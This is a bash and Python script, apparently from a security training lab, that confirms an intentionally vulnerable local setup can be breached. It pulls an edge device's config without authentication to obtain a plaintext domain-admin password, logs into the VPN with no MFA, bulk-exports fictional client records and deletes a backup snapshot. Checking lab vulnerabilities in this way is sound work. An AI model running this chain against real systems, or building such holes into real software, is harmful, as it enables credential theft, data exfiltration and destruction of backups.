#!/usr/bin/env bash
# 脆弱構成（main）で、境界機器から始まる侵入の4つの構造要因が再現できることを確かめる。
# 期待どおりに再現できなかった時点で終了コード 1 で止まる（再現できない構成を「成功」と誤判定しない）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-25000}"
BASE_URL="http://127.0.0.1:${PORT}"

# ready 判定は variant を見ない（修正済み構成に当てたときは、攻撃の各段で失敗して終了コード 1 になる）
echo "=== [0] Waiting for lab readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); c=d.get("corp") or {}; sys.exit(0 if d.get("service")=="jusnity-lab-d218-edge" and c.get("service")=="jusnity-lab-d218-corp" and c.get("survey_files")==30 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-lab-d218 did not become ready on ${BASE_URL}" >&2
  exit 1
fi

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_corp -t -A -c "$1"
}

pre_detect="$(psql_q "SELECT count(*) FROM detection_events WHERE account_name = 'lab_user_suzuki';")"

python3 - "$BASE_URL" <<'PY'
import json
import sys
import urllib.error
import urllib.request

BASE = sys.argv[1]


def call(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            status, raw = r.status, r.read().decode("utf-8")
    except urllib.error.HTTPError as e:
        status, raw = e.code, e.read().decode("utf-8")
    try:
        return status, json.loads(raw)
    except ValueError:
        return status, raw


def fail(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)


print("=== [1] Edge device: unauthenticated management diag export from the external interface ===")
st, cfg = call("GET", "/mgmt/diag/export")
if st != 200 or not isinstance(cfg, dict):
    fail(f"expected 200 config export, got {st}")
bind = cfg.get("directory_bind") or {}
if cfg.get("firmware") != "4.2.0" or bind.get("account") != "lab_domain_admin" or not bind.get("password"):
    fail(f"expected vulnerable firmware and plaintext bind credentials, got firmware={cfg.get('firmware')} bind_keys={sorted(bind)}")
leaked_user, leaked_pw = bind["account"], bind["password"]
print(f"REPRODUCED [1]: firmware {cfg['firmware']} returned its config without auth (bind account={leaked_user}, plaintext password present)")

print("=== [2] Privileged account: leaked domain admin credentials open a VPN session without MFA ===")
st, r = call("POST", "/vpn/login", body={"username": leaked_user, "password": leaked_pw})
if st != 200 or not r.get("session_token"):
    fail(f"expected leaked domain admin to obtain a VPN session, got {st} {r}")
admin_tok = r["session_token"]
st, r = call("POST", "/vpn/login", body={"username": "lab_user_sato", "password": "DemoSato-Pass-01"})
if st != 200 or not r.get("session_token"):
    fail(f"expected password-only (no MFA) login to succeed on main, got {st} {r}")
sato_tok = r["session_token"]
print("REPRODUCED [2]: domain admin and a normal user both obtained VPN sessions with password only")

print("=== [3] Lateral access & exfiltration: no share ACL, bulk export allowed, detection is alert-only ===")
st, r = call("GET", "/vpn/corp/api/shares", admin_tok)
codes = [s.get("share_code") for s in r.get("shares", [])] if isinstance(r, dict) else []
if st != 200 or codes != ["general", "hr_internal", "survey_clients"]:
    fail(f"expected admin to enumerate all 3 shares, got {st} {codes}")
st, r = call("GET", "/vpn/corp/api/shares/survey_clients/export", admin_tok)
if st != 200 or r.get("count") != 30 or "090-0000-0001" not in json.dumps(r, ensure_ascii=False) or "@example.invalid" not in json.dumps(r):
    fail(f"expected bulk export of 30 fictional client records, got {st}")
st, r = call("GET", "/vpn/corp/api/shares/survey_clients/files/101", sato_tok)
if st != 200 or "山田 太郎" not in r.get("content_text", ""):
    fail(f"expected general-staff account to read a survey_clients file (no ACL), got {st}")
st, r = call("POST", "/vpn/login", body={"username": "lab_user_suzuki", "password": "DemoSuzuki-Pass-02"})
if st != 200:
    fail(f"suzuki login failed: {st}")
suzuki_tok = r["session_token"]
ok = 0
for fid in range(101, 131):
    st, r = call("GET", f"/vpn/corp/api/shares/survey_clients/files/{fid}", suzuki_tok)
    if st == 200 and "@example.invalid" in r.get("content_text", ""):
        ok += 1
if ok != 30:
    fail(f"expected all 30 rapid reads to succeed (no automatic block), got {ok}")
st, r = call("GET", "/vpn/corp/api/shares/general/files", suzuki_tok)
if st != 200:
    fail(f"expected suzuki session to remain usable after the burst, got {st}")
print("REPRODUCED [3]: all shares enumerable, 30 records exported in one request, and a 30-file burst was never blocked")
PY

post_detect="$(psql_q "SELECT count(*) FROM detection_events WHERE account_name = 'lab_user_suzuki' AND action = 'alert_only';")"
blocks="$(psql_q "SELECT count(*) FROM account_blocks;")"
if [[ "$post_detect" -le "$pre_detect" || "$blocks" != "0" ]]; then
  echo "FAIL: expected alert-only detection without blocking (alerts=${post_detect}, blocks=${blocks})" >&2
  exit 1
fi
echo "REPRODUCED [3b]: behavior detection logged ${post_detect} alert_only event(s) but account_blocks=0"

echo "=== [4] Backup integrity: backup operator can delete snapshots and the app DB role is SUPERUSER ==="
python3 - "$BASE_URL" <<'PY'
import json
import sys
import urllib.error
import urllib.request

BASE = sys.argv[1]


def call(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, json.loads(r.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8")


st, r = call("POST", "/vpn/login", body={"username": "lab_ops_backup", "password": "DemoOpsBk-Pass-03"})
if st != 200:
    sys.exit(f"FAIL: backup operator login failed: {st}")
tok = r["session_token"]
st, r = call("DELETE", "/vpn/corp/api/backups/1", tok)
if st != 200 or r.get("deleted") != 1:
    sys.exit(f"FAIL: expected snapshot 1 deletion to succeed on main, got {st} {r}")
print("REPRODUCED [4a]: DELETE /api/backups/1 succeeded")
PY

remaining="$(psql_q "SELECT count(*) FROM backup_snapshots WHERE snapshot_id = 1;")"
corp_super="$(psql_q "SELECT rolsuper FROM pg_roles WHERE rolname = 'lab_corp_app';")"
if [[ "$remaining" != "0" || "$corp_super" != "t" ]]; then
  echo "FAIL: expected snapshot 1 gone and lab_corp_app SUPERUSER (remaining=${remaining}, super=${corp_super})" >&2
  exit 1
fi
echo "REPRODUCED [4b]: snapshot 1 removed from backup_snapshots and lab_corp_app is SUPERUSER"
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
